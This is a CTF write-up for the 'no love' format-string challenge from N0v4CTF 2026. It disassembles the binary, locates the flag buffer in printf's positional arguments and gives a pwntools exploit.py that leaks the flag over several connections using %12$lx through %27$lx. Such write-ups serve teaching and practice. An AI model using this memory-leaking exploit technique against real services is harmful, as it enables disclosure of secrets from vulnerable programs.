---
title: no love
date: 2026-11-30
category: pwn
event: N0v4CTF 2026
standfirst: >-
  A one-shot format string (fmtstr1.c). The flag is loaded into a stack buffer and the vulnerable printf prints it back through positional arguments.
summary: N0v4CTF 2026 · one-shot format string, flag read verbatim from varargs
solver: w6rst
points: 500
files:
  - no-love
  - libc.so.6
  - ld-linux-x86-64.so.2
checksec:
  relro: Full
  canary: true
  nx: true
  pie: true
  rpath: none
  runpath: none
  fortify: false
---

## Challenge Analysis

`main` in this PIE/Full-RELRO binary does the following:

<div class="code">
<pre><code>127f  load canary into [rbp-8]
128e..13ef  zero 0x110 bytes of locals
13f5  call init()
1410  call open("flag.txt", 0, 0)
1451  call read(fd, rbp-0x110, 0x100)     ; flag lives here
145e  call close(fd)
146f  call printf("Your format string: ")
1488  call read(0, rbp-0x130, 0x1f)       ; 31 bytes of format string
149c  call printf(buf)
14b3  canary check</code></pre>
</div>

Two buffers matter:

<div class="code">
<pre><code>format buffer   rbp-0x130
flag buffer     rbp-0x110   (0x20 bytes higher)</code></pre>
</div>

The canary is checked, but it is never touched: the 31-byte `read` cannot reach it.

## Vulnerability

`printf(buf)` with no arguments again turns the input into a format string. The flag is already in memory at `rbp-0x110`, which is 0x20 bytes above the format buffer, i.e. exactly four qwords into the varargs region.

Local probing with a marker gives:

<div class="code">
<pre><code>arg 12 -&gt; "NVR{LOCA"
arg 13 -&gt; "L_LEAK_M"
arg 14 -&gt; "ARKER_AB"
arg 15 -&gt; "CDEFGH}\n"</code></pre>
</div>

The 31-byte input limit (`0x1f`) fits only about four specifiers per run, and unlike Echo-chamber this program performs a **single** `printf` — there is no loop, so one connection yields one line.

## Exploitation

Use four connections, each dumping four qwords (`%12$lx` .. `%15$lx`, then `%16$..19$`, etc.), and concatenate the little-endian results. Because the target bytes are in memory, `$lx` is enough; no pointer dereference is needed.

Run `python3 exploit.py <host> <port> REMOTE` (add `GDB` for a debugger session):

<div class="code">
  <div class="code-cap">exploit.py</div>
<pre><code><span class="k">import</span> sys
<span class="k">from</span> pwn <span class="k">import</span> *
<!-- -->
<span class="k">def</span> start(argv=[], *a, **kw):
    <span class="k">if</span> args.GDB:
        <span class="k">return</span> gdb.debug([exe] + argv, gdbscript=gdbscript, *a, **kw)
    <span class="k">elif</span> args.REMOTE:
        <span class="k">return</span> remote(sys.argv[<span class="n">1</span>], int(sys.argv[<span class="n">2</span>]), *a, **kw)
    <span class="k">else</span>:
        <span class="k">return</span> process([exe] + argv, *a, **kw)
<!-- -->
gdbscript = <span class="s">'''
init-pwndbg
set follow-fork-mode parent
set follow-exec-mode same
continue
'''</span>.format(**locals())
<!-- -->
exe = <span class="s">'./x/no-love/no-love'</span>
elf = context.binary = ELF(exe, checksec=<span class="k">False</span>)
context.terminal = [<span class="s">'tmux'</span>, <span class="s">'splitw'</span>, <span class="s">'-h'</span>]
context.log_level = <span class="s">'info'</span>   <span class="c"># 'debug' for packet tracing</span>
<!-- -->
<span class="k">def</span> logleak(name, val):  log.success(name+<span class="s">' = %#x'</span> % val)
<span class="k">def</span> loglibc(): log.success(<span class="s">'libc addr = %#x'</span> % libc.address)
<span class="k">def</span> logpie(): log.success(<span class="s">'pie addr = %#x'</span> % elf.address)
<span class="k">def</span> sa(delim,data): <span class="k">return</span> io.sendafter(delim,data)
<span class="k">def</span> sla(delim,line): <span class="k">return</span> io.sendlineafter(delim,line)
<span class="k">def</span> sl(line): <span class="k">return</span> io.sendline(line)
<!-- -->
<!-- -->
<span class="c"># ===========================================================</span>
<span class="c">#                    EXPLOIT GOES HERE</span>
<span class="c"># ===========================================================</span>
<!-- -->
<span class="c"># printf(buf) leaks flag[128] as raw qwords from arg 12.</span>
<span class="c"># Single read(0, buf, 0x1f) -&gt; one 31-byte line per connection, 4 args each.</span>
<!-- -->
flag = b<span class="s">""</span>
<span class="k">for</span> lo <span class="k">in</span> (<span class="n">12</span>, <span class="n">16</span>, <span class="n">20</span>, <span class="n">24</span>):
    io = start()
    sa(b<span class="s">'Your format string: '</span>,
       b<span class="s">"."</span>.join((<span class="s">"%%%d$lx"</span> % i).encode() <span class="k">for</span> i <span class="k">in</span> range(lo, lo + <span class="n">4</span>)))
    line = io.recvrepeat(<span class="n">2</span>)
    io.close()
    <span class="k">for</span> chunk <span class="k">in</span> line.split(b<span class="s">"."</span>):
        <span class="k">try</span>:
            flag += int(chunk.strip(), <span class="n">16</span>).to_bytes(<span class="n">8</span>, <span class="s">"little"</span>)
        <span class="k">except</span> ValueError:
            pass
    <span class="k">if</span> b<span class="s">"}"</span> <span class="k">in</span> flag:
        break
<!-- -->
log.success(<span class="s">"flag = "</span> + flag[: flag.index(b<span class="s">"}"</span>) + <span class="n">1</span>].decode(errors=<span class="s">"replace"</span>))</code></pre>
</div>
